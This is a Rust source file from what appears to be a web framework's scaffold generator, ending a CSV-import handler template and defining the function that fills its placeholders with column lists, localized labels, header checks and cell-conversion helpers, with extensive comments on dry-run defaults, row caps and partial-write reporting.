                    // Refuse WITHOUT reading the body: a rejected upload should
                    // cost no more than the part header. Dropping the field here
                    // lets the parser skip straight to the next part.
                    wrong_type = true;
                }
            }
            Some("commit") => {
                // The confirmation checkbox. An unchecked box submits NOTHING —
                // absence is what keeps the default a dry run — and any value
                // other than the ones below is treated as "not confirmed".
                //
                // Capped hard: the longest value this accepts is four bytes, but
                // an unnarrowed `bytes_limited()` would buffer up to the GLOBAL
                // `security.upload.max_file_size_bytes` (16 MiB by default)
                // before throwing it away.
                let value = String::from_utf8(field.with_max_bytes(64).bytes_limited().await?)
                    .unwrap_or_default();
                commit = matches!(value.trim(), "1" | "on" | "true" | "yes");
            }
            _ => {}
        }
    }
    // A refused or missing upload re-renders the form at 422 with the reason
    // inline, rather than 400ing an ordinary form submission. The confirmation
    // box comes back UNCHECKED even if the refused submit had it ticked: the
    // operator's next move is to choose a different file, and carrying the
    // confirmation over would commit that one — a file nobody has previewed —
    // on the first submit. "Unconfirmed means dry run" has to hold for every
    // upload, and a refusal is not a preview.
    let refusal: Option<String> = if wrong_type {
        Some(__L_NOT_CSV__)
    } else if uploaded.as_ref().is_none_or(Vec::is_empty) {
        Some(__L_NO_FILE__)
    } else {
        None
    };
    if let Some(message) = refusal {
        let page = __LAYOUT__(__L_TITLE__, __CP_IMPORT____FLASH_ARG__, html! {
            h1 { __L_HEADING__ }
            (import_form_body(__LOCALE_ARG__csrf.as_ref(), csrf_field.as_ref(), submit_token.as_ref(), submit_field.as_ref(), false, Some(&message)))
            (autumn_web::a11y::Link::new(paths::index(), __L_BACK__))
        });
        return Ok((autumn_web::reexports::http::StatusCode::UNPROCESSABLE_ENTITY, page).into_response());
    }
    let uploaded = uploaded.unwrap_or_default();
    // The row cap has to bind BEFORE the file is imported, not inside the row
    // handler: `import_csv` records a malformed row as a `CsvRowError` and moves
    // on WITHOUT calling the handler, so a file of nothing but malformed rows
    // would never reach an in-handler counter while still accumulating one error
    // string per row. Counting records first — a second parse over bytes already
    // capped at `MAX_IMPORT_BYTES`, discarding everything it reads — bounds that
    // for every shape of file, and refusing outright beats importing a prefix:
    // a partially imported spreadsheet is exactly the trap this route exists to
    // avoid, and the operator can split the file and run it twice.
__HEADER_CHECK__    if autumn_web::data::csv::count_data_rows(&uploaded[..]) > MAX_IMPORT_ROWS {
        let page = __LAYOUT__(__L_TITLE__, __CP_IMPORT____FLASH_ARG__, html! {
            h1 { __L_HEADING__ }
            (import_form_body(__LOCALE_ARG__csrf.as_ref(), csrf_field.as_ref(), submit_token.as_ref(), submit_field.as_ref(), false, Some(&__L_TOO_MANY_ROWS__)))
            (autumn_web::a11y::Link::new(paths::index(), __L_BACK__))
        });
        return Ok((autumn_web::reexports::http::StatusCode::UNPROCESSABLE_ENTITY, page).into_response());
    }
    let options = autumn_web::data::csv::ImportOptions {
        mode: if commit {
            autumn_web::data::csv::ImportMode::Insert
        } else {
            autumn_web::data::csv::ImportMode::DryRun
        },
        ..autumn_web::data::csv::ImportOptions::default()
    };
    // The validated rows and the CSV line each came from, kept in step so a
    // write failure is reported against the line the operator sees in their
    // spreadsheet. Filled only on the commit path: a dry run validates each row
    // and drops it.
    let mut pending_lines: Vec<u64> = Vec::new();
    let mut pending_rows: Vec<New__PASCAL__> = Vec::new();
    // Whether the file supplied a value for a column this import cannot set.
    let __DISCARDED_MUT__discarded_seen = false;
    let mut report = autumn_web::data::csv::import_csv(&uploaded[..], &options, |line, row, _mode| {__DISCARDED_PROBE__
        let encoded = url::form_urlencoded::Serializer::new(String::new())
            .extend_pairs(row.iter().filter_map(|(key, value)| {
                // The column name with surrounding whitespace removed. Some
                // exporters write `a, b, c`, and RFC 4180 treats that space as
                // part of the name — so the raw key would be `" b"`, which
                // matches no field on `{Pascal}Form` and no entry in the column
                // lists the cell rules below consult. `decode_form` ignores a key
                // it does not know and serde defaults the field that key was
                // meant to fill, so without this a padded header would import a
                // column's values as `false`/`None` while reporting success.
                //
                // This MUST match how `csv_required_columns()` is compared against
                // the header above: that check trims too, so a padded file gets
                // past it, and the two have to agree about what a column is
                // called or the check would be guaranteeing something this line
                // then breaks. A column whose name is genuinely padded cannot
                // exist here — form fields are Rust identifiers.
                let key = key.trim();
                // A column the import cannot set never reaches the decoder.
                // Serde ignores a field the form does not have, so this is a
                // second guard.
                if CSV_IGNORED_COLUMNS.contains(&key) {
                    return None;
                }
                Some((key, __CELL_CALL__))
            }))
            .finish();
        let form = match decode_form(Bytes::from(encoded)) {
            Ok(form) => form,
            Err(err) => return autumn_web::data::csv::ImportRowResult::RowError(err.to_string()),
        };
        let changeset = form.into_changeset();
        if !changeset.is_valid() {
            // Report the alphabetically first failing column, so the message is
            // stable run to run (`errors()` is a `HashMap`; its order is not).
            let mut failed: Vec<(&String, &Vec<String>)> = changeset.errors().iter().collect();
            failed.sort_by(|left, right| left.0.cmp(right.0));
            // `into_iter().next()`, not `first()`: this module imports
            // `diesel::prelude::*`, whose `RunQueryDsl::first` is also in scope
            // and wins the method lookup on a `Vec`.
            if let Some((column, messages)) = failed.into_iter().next() {
                return autumn_web::data::csv::ImportRowResult::FieldError {
                    column: column.clone(),
                    message: messages.join(", "),
                };
            }
        }
        let new = match into_new(changeset.data()) {
            Ok(new) => new,
            Err(err) => return autumn_web::data::csv::ImportRowResult::RowError(err.to_string()),
        };
        if commit {
            pending_lines.push(line);
            pending_rows.push(new);
        }
        autumn_web::data::csv::ImportRowResult::Inserted
    });
    // Set when the write itself fails rather than a row failing: some earlier
    // chunk may already be committed, so the page has to say so instead of
    // 500ing on a half-finished import.
    let mut write_failure: Option<String> = None;
    // Rows the DATABASE stage rejected, as opposed to rows that failed to parse
    // or validate. Only these carry the after-commit-hook caveat the report
    // notes: a parse failure never reached the database at all.
    let mut write_failures: usize = 0;
    if commit {
        // NOT `?`. `save_many_skip_invalid` isolates the failures that a row's
        // own values cause, but a chunk that fails for another reason — a
        // statement timeout, a serialization failure, a dropped connection —
        // aborts the whole call, DISCARDING the successes it had already
        // accumulated while every earlier chunk stays committed. A bare 500 there
        // would tell the operator nothing about what landed, and their only move
        // (re-upload) would duplicate it, because this import is insert-only.
        match repo.save_many_skip_invalid(&pending_rows).await {
            Ok((saved, failures)) => {
                // Take the inserted count from what the DATABASE returned rather
                // than from what the parse pass counted: a row that validated and
                // then lost a unique race is a failure, and
                // `inserted + errors = rows read` has to keep holding or the
                // report is lying about what happened.
                report.inserted = saved.len() as u64;
                write_failures = failures.len();
                for (index, failure) in failures {
                    let line = pending_lines.get(index).copied().unwrap_or_default();
                    report.errors.push(autumn_web::data::csv::CsvRowError::row(line, failure.to_string()));
                }
                // Back into file order. Validation errors were collected row by
                // row, but the write failures above are appended after all of
                // them, so unsorted the report would read 3, 7, 12, then 2, 5 —
                // against a file the operator is reading top to bottom.
                report.errors.sort_by_key(|error| error.line);
            }
            Err(err) => {
                autumn_web::reexports::tracing::error!(
                    error = %err,
                    rows = pending_rows.len(),
                    "__PLURAL__ CSV import failed partway through the write"
                );
                // `report.inserted` is DELIBERATELY left as the parse pass
                // counted it. How many rows actually landed is unknowable here —
                // the call aborted with earlier chunks already committed — and
                // zeroing it would collapse `total_rows()`, the file's own size,
                // to the error count: a report that says "0 rows read" about a
                // file of ten thousand. The count stays "rows that reached the
                // write", and the banner above it says it is not a commit count.
                write_failure = Some(err.to_string());
            }
        }
    }
    let page = __LAYOUT__(__L_TITLE__, __CP_IMPORT____FLASH_ARG__, html! {
        h1 { __L_HEADING__ }
        (import_report_view(__LOCALE_ARG__&report, commit, write_failure.as_deref(), write_failures, discarded_seen))
        (import_form_body(__LOCALE_ARG__csrf.as_ref(), csrf_field.as_ref(), submit_token.as_ref(), submit_field.as_ref(), false, None))
        (autumn_web::a11y::Link::new(paths::index(), __L_BACK__))
    });
    Ok(page.into_response())
}
"#;

/// Fill [`CSV_IMPORT_TEMPLATE`] in for one resource.
///
/// `authz_params` is the `State` + `Session` pair the record policy needs,
/// already comma-terminated (empty without policy wiring), and `authz_call` the
/// `authorize_create` line that goes with it. The import authorizes exactly as
/// `create` does — context-only, once for the submit — because like `create` it
/// has no loaded row to authorize against. A per-row rule therefore does NOT
/// apply here any more than it applies to a hand-typed create; if your policy
/// needs one, add the check inside the row closure below.
#[allow(
    clippy::too_many_arguments,
    clippy::too_many_lines,
    reason = "one slot-filling call per emitted string — splitting it would put \
              the template's placeholders and their values in different functions"
)]
pub(super) fn render_csv_import_section(
    pascal_name: &str,
    plural: &str,
    snake_name: &str,
    layout_fn: &str,
    cp_import: &str,
    flash_arg: &str,
    authz_params: &str,
    authz_call: &str,
    // Columns the export's `csv_text_cell` formula guard covers. The import undoes the guard on
    // exactly these, so a round trip neither adds nor strips an apostrophe. Empty emits no
    // inverse: an unused `fn` warns in the user's app.
    text_columns: &[&str],
    // Columns the export writes but the form cannot set (`id`, `created_at`, a `--default`ed
    // column, `position`, an `Attachment`). The upload page names them so an operator does not
    // edit one and see nothing happen.
    ignored_columns: &[&str],
    // Every exported column `{Pascal}Form` can set at generation time. The required header set
    // is the live `csv_columns()` intersected with this (#2331).
    settable_columns: &[&str],
    // Boolean columns, each with whether a blank cell means `false` (non-nullable). Spreadsheets
    // write `TRUE`/`1`/`yes`/blank, which serde's `bool` rejects.
    bool_columns: &[(&str, bool)],
    labels: &scaffold_i18n::ViewLabels,
) -> String {
    // The view helpers take the locale by reference (they only forward it to `t!`); the
    // handlers take the extractor by value (#1349). All three are empty without `--i18n`.
    let (locale_param, locale_ref_param, locale_arg) = if labels.enabled() {
        (
            "locale: Locale,\n    ",
            "locale: &autumn_web::i18n::Locale,\n    ",
            "&locale, ",
        )
    } else {
        ("", "", "")
    };
    // A per-resource key, like "New {Pascal}": a translator cannot agree an article or
    // adjective with a noun passed in as an argument.
    let import_key = format!("{snake_name}.import");
    let import_english = format!("Import {pascal_name}s");
    // Owned `String` in both modes, so the handler's `Option<String>` has one type.
    let not_csv_english = "That file is not a .csv - choose a CSV file and try again.";
    let no_file_english = "Choose a CSV file to import.";
    // Ignored columns worth a warning when a file carries them. `id` and `created_at` are in
    // every exported file, so flagging them would fire on every round trip.
    let discarded_columns: Vec<&str> = ignored_columns
        .iter()
        .copied()
        .filter(|name| *name != "id" && *name != "created_at")
        .collect();
    // The required header set is derived at request time (#2331): `csv_required_columns()`
    // subtracts what the import cannot set from the live `csv_columns()`, so a column dropped
    // from the export never leaves a stale requirement.
    //
    // Without the header check, a file sharing no column names with the model still imports:
    // `decode_form` ignores unknown headers, and a form whose fields all default decodes each
    // row into a blank record. Refuse the wrong file up front instead.
    let settable_names = settable_columns
        .iter()
        .map(|name| format!("\"{name}\""))
        .collect::<Vec<_>>()
        .join(", ");
    let required_columns_const =
        CSV_REQUIRED_COLUMNS_FN.replace("__SETTABLE_COLUMNS__", &settable_names);
    let header_check = [
        "    let header = autumn_web::data::csv::read_header(&uploaded[..]);",
        "    let missing: Vec<&str> = csv_required_columns()",
        "        .into_iter()",
        "        .filter(|column| !header.iter().any(|found| found.trim() == *column))",
        "        .collect();",
        "    if !missing.is_empty() {",
        "        let page = __LAYOUT__(__L_TITLE__, __CP_IMPORT____FLASH_ARG__, html! {",
        "            h1 { __L_HEADING__ }",
        "            (import_form_body(__LOCALE_ARG__csrf.as_ref(), csrf_field.as_ref(), submit_token.as_ref(), submit_field.as_ref(), false, Some(&format!(\"{}: {}\", __L_MISSING_COLUMNS__, missing.join(\", \")))))",
        "            (autumn_web::a11y::Link::new(paths::index(), __L_BACK__))",
        "        });",
        "        return Ok((autumn_web::reexports::http::StatusCode::UNPROCESSABLE_ENTITY, page).into_response());",
        "    }",
        "",
    ]
    .join("\n");
    // With no discarded column, emit no const, probe or markup, and underscore the unused
    // binding so the generated app compiles warning-free.
    let (discarded_mut, discarded_param) = if discarded_columns.is_empty() {
        ("", "_discarded_seen")
    } else {
        ("mut ", "discarded_seen")
    };
    let (discarded_const, discarded_probe, discarded_markup) = if discarded_columns.is_empty() {
        (String::new(), String::new(), String::new())
    } else {
        let names = discarded_columns
            .iter()
            .map(|name| format!("\"{name}\""))
            .collect::<Vec<_>>()
            .join(", ");
        // Looked up only in this branch: `ViewLabels` records a key when asked, and a key for
        // markup this model does not emit is left unreferenced in `i18n/en.ftl`, which
        // `autumn i18n check --strict` rejects.
        let discarded_label = labels.markup(
            "common.import.columns.discarded",
            "This file carries values for columns the import cannot set, and they were ignored",
        );
        (
            format!(
                "/// Columns this import silently cannot set, EXCLUDING the two the\n\
                 /// database always assigns (`id`, `created_at`) — those are in every\n\
                 /// exported file and warning about them would fire on every ordinary\n\
                 /// round trip. These are the ones an operator can edit in a\n\
                 /// spreadsheet and watch do nothing, so the report says so when the\n\
                 /// uploaded file actually carries a value for one.\n\
                 const CSV_DISCARDED_COLUMNS: &[&str] = &[{names}];\n\n"
            ),
            "\n        if !discarded_seen {\n            \
             discarded_seen = CSV_DISCARDED_COLUMNS.iter().any(|column| {\n                \
             row.iter().any(|(key, value)| {\n                    \
             // The row map is keyed by the header's RAW names, while the\n                    \
             // header check and the decoder below both trim — a file headed\n                    \
             // `title, tag` (the space RFC 4180 keeps) decodes fine but\n                    \
             // `row.get(\"tag\")` would miss the `\" tag\"` entry and the\n                    \
             // alert would never fire. Probe the trimmed keys so all three\n                    \
             // consumers agree about what a column is called.\n                    \
             key.trim() == *column && !value.trim().is_empty()\n                \
             })\n            \
             });\n        }"
                .to_owned(),
            [
                "",
                "        // The file supplied a value for a column this import cannot set.",
                "        // Silently dropping an operator's edit is the one failure this",
                "        // report could otherwise hide completely.",
                "        @if discarded_seen {",
                "            p role=\"alert\" {",
                &format!("                {discarded_label}"),
                "                \": \"",
                "                code { (CSV_DISCARDED_COLUMNS.join(\", \")) }",
                "            }",
                "        }",
            ]
            .join("\n"),
        )
    };
    let (ignored_columns_const, ignored_columns_markup) = if ignored_columns.is_empty() {
        (String::new(), String::new())
    } else {
        let names = ignored_columns
            .iter()
            .map(|name| format!("\"{name}\""))
            .collect::<Vec<_>>()
            .join(", ");
        // Looked up only in this branch, like the discarded-columns label above.
        let ignored_label = labels.markup(
            "common.import.columns.ignored",
            "Columns in the file that this import cannot set",
        );
        (
            format!(
                "/// Exported columns the import cannot set — the database assigns\n\
                 /// them, or `{{Pascal}}Form` does not carry them. Named on the upload\n\
                 /// page (they are column NAMES, not prose, so they are not\n\
                 /// translated) rather than left for the operator to discover by\n\
                 /// editing one and watching nothing happen.\n\
                 const CSV_IGNORED_COLUMNS: &[&str] = &[{names}];\n\n"
            ),
            [
                "",
                "        p {",
                &format!("            {ignored_label}"),
                "            \": \"",
                "            code { (CSV_IGNORED_COLUMNS.join(\", \")) }",
                "        }",
            ]
            .join("\n"),
        )
    };
    // Each helper is emitted only where a column needs it: an unused `fn` is a `dead_code`
    // warning in the user's app.
    let cell_call = match (!text_columns.is_empty(), !bool_columns.is_empty()) {
        (true, true) => "csv_bool_cell(key, csv_unguard_cell(key, value))",
        (true, false) => "csv_unguard_cell(key, value)",
        (false, true) => "csv_bool_cell(key, value)",
        (false, false) => "value.as_str()",
    };
    let mut cell_fns = String::new();
    if !text_columns.is_empty() {
        let names = text_columns
            .iter()
            .map(|name| format!("\"{name}\""))
            .collect::<Vec<_>>()
            .join(", ");
        cell_fns.push_str(&CSV_UNGUARD_CELL_FN.replace(
            "__TEXT_COLUMNS_CONST__",
            &format!(
                "/// The exported columns the export's `csv_text_cell` formula guard\n\
                 /// applies to — the text-backed ones. Kept beside the inverse below so\n\
                 /// the two halves of the guard are edited together: dropping a column\n\
                 /// from `csv_text_cell` without dropping it here would strip an\n\
                 /// apostrophe the export never added.\n\
                 const CSV_TEXT_COLUMNS: &[&str] = &[{names}];\n\n"
            ),
        ));
    }
    if !bool_columns.is_empty() {
        let entries = bool_columns
            .iter()
            .map(|(name, blank_is_false)| format!("(\"{name}\", {blank_is_false})"))
            .collect::<Vec<_>>()
            .join(", ");
        cell_fns.push_str(&CSV_BOOL_CELL_FN.replace(
            "__BOOL_COLUMNS_CONST__",
            &format!(
                "/// The boolean columns, and whether a BLANK cell means `false` for\n\
                 /// each. A non-nullable `bool` takes `false` — that is what an\n\
                 /// unchecked checkbox means, and the form's `#[serde(default)]`\n\
                 /// already encodes it — while a nullable one keeps the blank, which\n\
                 /// `decode_form` strips to `None`.\n\
                 const CSV_BOOL_COLUMNS: &[(&str, bool)] = &[{entries}];\n\n"
            ),
        ));
    }
    CSV_IMPORT_TEMPLATE
        .replace("__REQUIRED_COLUMNS_CONST__", &required_columns_const)
        .replace("__HEADER_CHECK__", &header_check)
        .replace(
            "__L_MISSING_COLUMNS__",
            &labels.expr(
                "common.import.error.missing.columns",
                "That file is missing columns this import needs",
                "\"That file is missing columns this import needs\"",
                &[],
            ),
        )
        .replace("__DISCARDED_MUT__", discarded_mut)
        .replace("__DISCARDED_PARAM__", discarded_param)
        .replace("__DISCARDED_CONST__", &discarded_const)
        .replace("__DISCARDED_PROBE__", &discarded_probe)
        .replace("__DISCARDED_MARKUP__", &discarded_markup)
        .replace("__IGNORED_COLUMNS_CONST__", &ignored_columns_const)
        .replace("__IGNORED_COLUMNS_MARKUP__", &ignored_columns_markup)
        .replace("__CELL_FNS__", &cell_fns)
        .replace("__CELL_CALL__", cell_call)
        .replace("__LOCALE_REF_PARAM__", locale_ref_param)
        .replace("__LOCALE_PARAM__", locale_param)
        .replace("__LOCALE_ARG__", locale_arg)
        .replace("__AUTHZ_PARAMS__", authz_params)
        .replace("__AUTHZ_CALL__", authz_call)
        .replace("__LAYOUT__", layout_fn)
        .replace("__CP_IMPORT__", cp_import)
        .replace("__FLASH_ARG__", flash_arg)
        .replace("__L_TITLE__", &labels.lit_ref(&import_key, &import_english))
        .replace(
            "__L_HEADING__",
            &labels.markup(&import_key, &import_english),
        )
        .replace("__L_BACK__", &labels.lit("common.back", "Back to list"))
        .replace(
            "__L_COLUMNS__",
            &labels.markup("common.import.columns", "Expected columns"),
        )
        .replace(
            "__L_COLUMNS_NOTE__",
            &labels.markup(
                "common.import.columns.note",
                "Copy this line as your file's first row. Columns the file adds beyond it are ignored. Every row is inserted as a NEW record — an existing record is never matched or updated, so re-uploading a file duplicates it.",
            ),
        )
        .replace(
            "__L_FILE__",
            &labels.markup("common.import.file", "CSV file"),
        )
        .replace(
            "__L_COMMIT__",
            &labels.markup(
                "common.import.commit",
                "Import for real (leave unchecked to preview)",
            ),
        )
        .replace(
            "__L_UPLOAD__",
            &labels.lit("common.import.upload", "Upload"),
        )
        .replace(
            "__L_PREVIEW__",
            &labels.markup("common.import.preview", "Import preview"),
        )
        .replace(
            "__L_COMPLETE__",
            &labels.markup("common.import.complete", "Import complete"),
        )
        .replace(
            "__L_ROWS_READ__",
            &labels.markup("common.import.rows.read", "Rows read"),
        )
        .replace(
            "__L_ROWS_INSERTABLE__",
            &labels.markup("common.import.rows.insertable", "Rows that would insert"),
        )
        .replace(
            "__L_ROWS_INSERTED__",
            &labels.markup("common.import.rows.inserted", "Rows inserted"),
        )
        .replace(
            "__L_ROWS_FAILED__",
            &labels.markup("common.import.rows.failed", "Rows with errors"),
        )
        .replace(
            "__L_WRITE_FAILED__",
            &labels.markup(
                "common.import.write.failed",
                "The write failed partway through. Rows already committed are NOT listed below — check the list view before uploading this file again, or it will import them twice",
            ),
        )
        .replace(
            "__L_TOO_MANY_ROWS__",
            &labels.expr(
                "common.import.error.too.many.rows",
                "That file has more rows than this route imports at once. Split it and upload the parts.",
                "\"That file has more rows than this route imports at once. Split it and upload the parts.\".to_owned()",
                &[],
            ),
        )
        .replace(
            "__L_WRITE_CAVEAT__",
            &labels.markup(
                "common.import.write.caveat",
                "A row listed as failed below may still have been written: an after-create hook runs once the insert has committed, and a failure there is reported here. Check the list view before importing this file again.",
            ),
        )
        .replace(
            "__L_MORE_ERRORS__",
            &labels.markup("common.import.rows.more", "Further errors not listed"),
        )
        .replace(
            "__L_NO_ERRORS__",
            &labels.markup("common.import.rows.clean", "No row errors."),
        )
        .replace("__L_LINE__", &labels.markup("common.import.line", "Line"))
        .replace(
            "__L_COLUMN__",
            &labels.markup("common.import.column", "Column"),
        )
        .replace(
            "__L_PROBLEM__",
            &labels.markup("common.import.problem", "Problem"),
        )
        .replace(
            "__L_NOT_CSV__",
            &labels.expr(
                "common.import.error.not.csv",
                not_csv_english,
                &format!("\"{not_csv_english}\".to_owned()"),
                &[],
            ),
        )
        .replace(
            "__L_NO_FILE__",
            &labels.expr(
                "common.import.error.no.file",
                no_file_english,
                &format!("\"{no_file_english}\".to_owned()"),
                &[],
            ),
        )
        .replace("__PASCAL__", pascal_name)
        .replace("__PLURAL__", plural)
}
